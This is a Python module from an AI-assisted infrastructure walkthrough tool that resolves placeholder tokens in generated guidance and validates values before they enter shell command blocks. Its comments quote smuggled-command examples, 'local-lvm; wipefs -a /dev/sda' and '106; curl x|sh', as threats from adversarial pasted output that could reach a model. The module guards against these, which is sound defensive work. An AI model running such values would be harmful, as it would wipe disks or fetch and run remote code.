"""Placeholder resolution + substitution learning — extracted from assist_guide.py.

§17.856 (audit "assist decomposition") — the <SCREAMING_SNAKE> placeholder
lifecycle: detect placeholders in guidance (find_placeholders), resolve them from
the operator's environment/facts (resolve_placeholders, §17.851), and learn
concrete substitutions from a submit (extract_substitutions, §17.490). Self-
contained apart from model_router; every name re-exported from assist_guide.
"""

from __future__ import annotations

from typing import Optional

import ipaddress
import json
import logging
import re

from app import model_router
from app.config import settings
from app.utils.tool_call_args import read_tool_args

logger = logging.getLogger("scaffold.assist_guide")


_PLACEHOLDER_TOKEN_RE = re.compile(r"<([A-Z][A-Z0-9_\-]{1,48})>")


# §17.854 (audit C3) — a resolver value is substituted verbatim into guidance
# that often becomes a shell command block, then auto-pinned and applied
# DETERMINISTICALLY forever. Reject any value carrying a shell metacharacter so a
# model (fed adversarial pasted output) can't inject e.g. `local-lvm; wipefs -a
# /dev/sda`. Also excludes the pre-existing `<` (nested token) and newline bars.
_UNSAFE_RESOLVER_VALUE_RE = re.compile(r"[;&|$`<>\n\r]")
_MAX_PLACEHOLDER_VALUE = 200
_HOSTNAME_RE = re.compile(r"^(?=.{1,253}$)[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*\.?$")


def _token_kind(token: str) -> str:
    """§17.2528 — what shape a placeholder's value must have, read from its NAME."""
    t = (token or "").upper().replace("-", "_")
    parts = t.split("_")
    if any(p in ("VMID", "CTID", "VMIDS") for p in parts) or t in ("ID", "VM_ID", "CT_ID", "GUEST_ID"):
        return "vmid"
    if "PORT" in parts:
        return "port"
    if any(p in ("IP", "IPV4", "IPV6", "ADDR", "ADDRESS") for p in parts):
        return "ip"
    if any(p in ("HOST", "HOSTNAME", "FQDN") for p in parts):
        return "host"
    return "generic"


def safe_placeholder_value(token: str, value) -> Optional[str]:
    """§17.2528 — the ONE check every substitution passes (operator pins, this node's learned pins, the
    model resolver, values learned from a paste): the value as it may enter a command block, or None
    to refuse it. A token whose kind is known by its name gets an ALLOW-list shape (VMID/CTID digits,
    PORT 1-65535, IP via ipaddress, HOST a hostname or an address); anything else is refused on a shell
    metacharacter or over 200 chars. §17.854 C3 guarded only the model resolver, so a value read out of
    pasted output (`106; curl x|sh`) or pinned in Layer 1 went into the copy-paste block verbatim."""
    v = str(value if value is not None else "").strip()
    if not v or len(v) > _MAX_PLACEHOLDER_VALUE or _UNSAFE_RESOLVER_VALUE_RE.search(v):
        return None
    kind = _token_kind(token)
    if kind == "vmid":
        return v if re.fullmatch(r"\d{2,9}", v) else None
    if kind == "port":
        return v if re.fullmatch(r"\d{1,5}", v) and 1 <= int(v) <= 65535 else None
    if kind in ("ip", "host"):
        try:
            ipaddress.ip_address(v.split("/", 1)[0] if kind == "ip" else v)
            return v
        except ValueError:
            pass
        if kind == "ip":
            return None
        return v if _HOSTNAME_RE.match(v) else None
    return v


_PLACEHOLDER_RESOLVER_TOOL = model_router.Tool(
    name="resolve_placeholders",
    description=(
        "Map each placeholder token to a concrete value from the operator's "
        "known facts, or a suggested fitting name for free-choice identifiers, "
        "or mark it unknown."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "resolutions": {
                "type": "array",
                "items": {
                    "type": "object",
                    "properties": {
                        "token": {"type": "string", "description": "The placeholder name WITHOUT angle brackets."},
                        "value": {"type": "string", "description": "Concrete value, or empty when unknown."},
                        "kind": {"type": "string", "enum": ["known", "suggested", "unknown"],
                                 "description": "known = stated in the facts/profile; suggested = a free-choice name you propose; unknown = only the operator can supply it."},
                    },
                    "required": ["token", "kind"],
                },
            },
        },
        "required": ["resolutions"],
    },
)


_PLACEHOLDER_RESOLVER_SYSTEM = (
    "You resolve placeholder tokens in an operator walkthrough. For each token: "
    "if the operator's facts/profile state the actual value (an IP, URL, hostname, "
    "storage name, interface), return it EXACTLY as stated with kind=known. If the "
    "token names something NEW the operator is free to name (a new VM/container "
    "name, VMID, dataset, service user), propose ONE short fitting name for THIS "
    "project with kind=suggested. Only when neither applies (secrets, passwords, "
    "values truly not in the facts) use kind=unknown with an empty value. Never "
    "invent a kind=known value that is not literally supported by the facts. "
    "ENTITY NAMES BELONG TO THEIR ENTITY (§17.892): a hostname/name in the "
    "facts identifies THAT device (a switch, an existing container). When the "
    "token names a NEW entity this step creates, NEVER reuse another entity's "
    "name — propose a fresh fitting one (kind=suggested). "
    "Each value must be ONLY that token's own part — when tokens compose (e.g. "
    "<POOL>/<DATASET>), never return a value that already includes a "
    "neighboring token's value."
)


def _supported_by_facts(value: str, facts: list, env: dict) -> bool:
    """§17.1015 — is `value` literally present in the grounding it claims?

    The resolver is told to return a known value "EXACTLY as stated", so a
    genuine kind=known value is a substring of the facts, the profile, or an
    existing pinned substitution. Case-insensitive; everything else about the
    comparison is deliberately literal, because the failure being prevented is
    a plausible-looking value that resembles the facts without appearing in
    them.
    """
    v = (value or "").strip().lower()
    if not v:
        return False
    hay = " \n ".join([
        *(str(f) for f in (facts or [])),
        str((env or {}).get("profile") or ""),
        *(f"{k} {x}" for k, x in ((env or {}).get("substitutions") or {}).items()),
    ]).lower()
    return v in hay


async def resolve_placeholders(
    *, text: str, session_id: str, environment: Optional[dict],
    step_title: str = "", role: str = "model_general", db=None,
    node_key: str | None = None,
) -> tuple[str, dict]:
    """§17.851 — substitute <PLACEHOLDER> tokens in generated guidance.

    Returns ``(new_text, applied)`` where ``applied`` maps token →
    ``{"value": ..., "kind": known|suggested}``. Unknown tokens stay in the
    text. Fail-soft: any error returns the original text and ``{}``.

    §17.892 — deterministic Layer 1 draws from TWO scopes: the operator's
    explicit global pins (verbatim everywhere, §17.850) and the auto-pins
    learned ON THIS node (regeneration determinism for the same step). Auto-
    pins from OTHER nodes never apply here — the live incident: the switch
    step's auto-pinned HOSTNAME=DarthSidious deterministically named the
    PalWorld VM after the HP switch. Cross-step value flow goes through the
    facts-grounded model layer below, which exercises judgment.
    """
    try:
        tokens = list(dict.fromkeys(_PLACEHOLDER_TOKEN_RE.findall(text or "")))
        if not tokens:
            return text, {}
        env = environment or {}
        subs = {str(k).upper(): str(v) for k, v in (env.get("substitutions") or {}).items() if str(v).strip()}
        node_subs = {}
        if node_key:
            node_subs = {
                str(k).upper(): str(v)
                for k, v in ((env.get("substitutions_by_node") or {}).get(node_key) or {}).items()
                if str(v).strip()
            }
        # §17.2528 — Layer 1 values pass the same check as every other source; a refused one is dropped
        # (the token then goes to the model layer or stays a visible <PLACEHOLDER>), never substituted.
        for _scope, _vals in (("operator", subs), ("learned", node_subs)):
            for _k in list(_vals):
                if safe_placeholder_value(_k, _vals[_k]) is None:
                    logger.warning("assist_placeholder_value_refused scope=%s token=%s value=%r",
                                   _scope, _k, _vals[_k][:60])
                    _vals.pop(_k)
        applied: dict = {}
        out = text
        # Layer 1 — deterministic: pinned values win, no model involved.
        # Operator globals outrank this node's auto-pins on a key collision.
        for tok in list(tokens):
            v = subs.get(tok.upper())
            src = "operator"
            if not v:
                v = node_subs.get(tok.upper())
                src = "learned"  # §17.892 — this node's own auto-pin
            if not v and tok.upper() == "RUNNER_TOKEN" and db is not None:
                # §17.2440 — the engine holds this value: a brief names it, never carries it (no model sees it)
                from app.modules.engine_setup import _registered_runner_token
                v = await _registered_runner_token(db)
                src = "engine"
            if v:
                out = out.replace(f"<{tok}>", v)
                applied[tok] = {"value": v, "kind": "known", "source": src}
                tokens.remove(tok)
        # Layer 2 — model-mapped against the facts ledger.
        facts = [str(f).strip() for f in (env.get("facts") or []) if str(f).strip()]
        if tokens and (facts or env.get("profile")):
            user = (
                (f"Step: {step_title}\n\n" if step_title else "")
                + "Operator facts:\n" + "\n".join(f"- {f}" for f in facts[:40])
                + (f"\n\nOperator profile: {env.get('profile')}" if env.get("profile") else "")
                + "\n\nPlaceholder tokens to resolve:\n"
                + "\n".join(f"- {t}" for t in tokens)
                + "\n\nCall resolve_placeholders with one entry per token."
            )
            resp = await model_router.tool_call(
                [
                    {"role": "system", "content": _PLACEHOLDER_RESOLVER_SYSTEM},
                    {"role": "user", "content": user},
                ],
                [_PLACEHOLDER_RESOLVER_TOOL],
                role=role,
                temperature=0.1,
                max_tokens=1024,
                tool_choice="auto",
            )
            if resp.success and resp.tool_calls:
                for r in (resp.tool_calls[0].arguments or {}).get("resolutions") or []:
                    tok = str(r.get("token") or "").strip().strip("<>")
                    val = str(r.get("value") or "").strip()
                    kind = r.get("kind")
                    if (tok in tokens and kind in ("known", "suggested") and val
                            and safe_placeholder_value(tok, val) is not None):   # §17.2528
                        # §17.1015 — ENFORCE the system prompt's own rule:
                        # "Never invent a kind=known value that is not literally
                        # supported by the facts." It was a request, and the
                        # model declined it. Live (T35, 2026-09-11 02:09): the
                        # facts list `jellyfin.local`, `panel.local` etc. from
                        # the Caddyfile; the resolver returned
                        # YOUR_DOMAIN=home.local as kind=known, and the operator
                        # was told `home.local` came "from your environment".
                        # `home.local` appears 0 times in the 40 facts.
                        #
                        # A value is only KNOWN if it is literally in the
                        # grounding it claims to come from. Anything else is a
                        # proposal, and is labelled as one — the value still
                        # fills in (an unresolved <PLACEHOLDER> helps nobody),
                        # but it stops carrying the authority of an observation.
                        if kind == "known" and not _supported_by_facts(val, facts, env):
                            logger.warning(
                                "assist_placeholder_unfounded_known token=%s "
                                "value=%r -> downgraded to suggested", tok, val[:60])
                            kind = "suggested"
                        out = out.replace(f"<{tok}>", val)
                        # source="model" — a model-suggested value; tagged so the
                        # SPA pin editor / meta can flag it as not operator-set
                        # (§17.854 C3), even after auto-pin makes it deterministic.
                        applied[tok] = {"value": val, "kind": kind, "source": "model"}
        if applied:
            notes = []
            for tok, r in applied.items():
                src = "from your environment" if r["kind"] == "known" else "suggested — rename if you like"
                notes.append(f"- `{tok}` → `{r['value']}` ({src})")
            out = out.rstrip() + "\n\n---\n**Values filled in:**\n" + "\n".join(notes)
            # §17.892 — auto-pin NODE-SCOPED so re-generating THIS step stays
            # deterministic, without the value leaking into every other step
            # that happens to use the same token name (the DarthSidious
            # incident). Only freshly-resolved values pin; Layer-1 hits are
            # already pinned in their own scope. Requires a node_key — without
            # one there is no honest scope, so nothing pins.
            fresh = {t: r["value"] for t, r in applied.items() if r["source"] == "model"}
            if db is not None and node_key and fresh:
                try:
                    from app.modules import assist_agent
                    await assist_agent.set_environment(
                        session_id=session_id,
                        substitutions_by_node={node_key: fresh},
                        db=db,
                    )
                except Exception:
                    logger.warning("assist_placeholder_autopin_failed session=%s", session_id)
                    from app.utils.best_effort import rollback_quietly   # §17.888(#14)
                    await rollback_quietly(db, where="assist_placeholder_autopin", log=logger)
        return out, applied
    except Exception as exc:
        logger.warning("assist_placeholder_resolver_failed: %s", exc)
        return text, {}


# A walkthrough emits operator-supplied slots as <SCREAMING_SNAKE> (or
# <kebab>) placeholders (prompt_assembly §17.361). 2+ chars to avoid matching
# stray "<x>" in pasted output.
_PLACEHOLDER_RE = re.compile(r"<([A-Za-z][A-Za-z0-9_-]{1,})>")


_LEARN_SUBS_TOOL = model_router.Tool(
    name="report_values",
    description=(
        "Report the concrete value the operator actually used for each named "
        "placeholder, read from their pasted command output / evidence. Include "
        "a placeholder ONLY if its value is clearly present in the evidence; "
        "omit any you cannot determine with confidence. Do NOT guess."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "values": {
                "type": "object",
                "description": "Map of PLACEHOLDER name (no angle brackets) → concrete value.",
                "additionalProperties": {"type": "string"},
            }
        },
        "required": ["values"],
    },
)


def find_placeholders(text: str) -> list[str]:
    """Distinct placeholder names (no brackets) in a walkthrough, order-preserved."""
    seen: dict[str, None] = {}
    for m in _PLACEHOLDER_RE.findall(text or ""):
        seen.setdefault(m, None)
    return list(seen.keys())


async def extract_substitutions(
    *, guidance_text: str, evidence: str, role: str | None = None,
) -> dict:
    """Learn concrete values the operator used for the walkthrough's placeholders.

    Cheap gate: if the guidance emitted no placeholders, return {} WITHOUT an
    LLM call. Otherwise a single tool_call fills the placeholders it can read
    from the evidence. Fail-soft → {}.
    """
    placeholders = find_placeholders(guidance_text)
    if not placeholders:
        return {}
    role = role or settings.assist_guide_model_role
    try:
        resp = await model_router.tool_call(
            [
                {"role": "system", "content": (
                    "You extract the concrete values an operator used, from the "
                    "command output they pasted. Only report a value you can see "
                    "in the evidence; omit the rest. Never guess."
                )},
                {"role": "user", "content": (
                    f"Placeholders to fill (omit any you can't determine): "
                    f"{', '.join(placeholders)}\n\n"
                    f"Operator evidence:\n{evidence[:6000]}\n\n"
                    "Call report_values."
                )},
            ],
            [_LEARN_SUBS_TOOL],
            role=role,
            temperature=0.0,
            max_tokens=1024,
            tool_choice="auto",
        )
    except Exception as exc:
        logger.warning("assist_learn_extract_failed: %s", exc)
        return {}
    if not resp.success or not resp.tool_calls:
        return {}
    raw = (resp.tool_calls[0].arguments or {}).get("values") or {}
    if not isinstance(raw, dict):
        return {}
    # Keep only placeholders we actually asked about, with non-empty string
    # values; strip stray angle brackets the model may echo.
    allowed = set(placeholders)
    out: dict[str, str] = {}
    for k, v in raw.items():
        key = str(k).strip().strip("<>")
        val = safe_placeholder_value(key, v)    # §17.2528 — pasted output is not trusted to be a value
        if key in allowed and val:
            out[key] = val
        elif key in allowed and str(v).strip():
            logger.warning("assist_learned_value_refused token=%s value=%r", key, str(v)[:60])
    return out
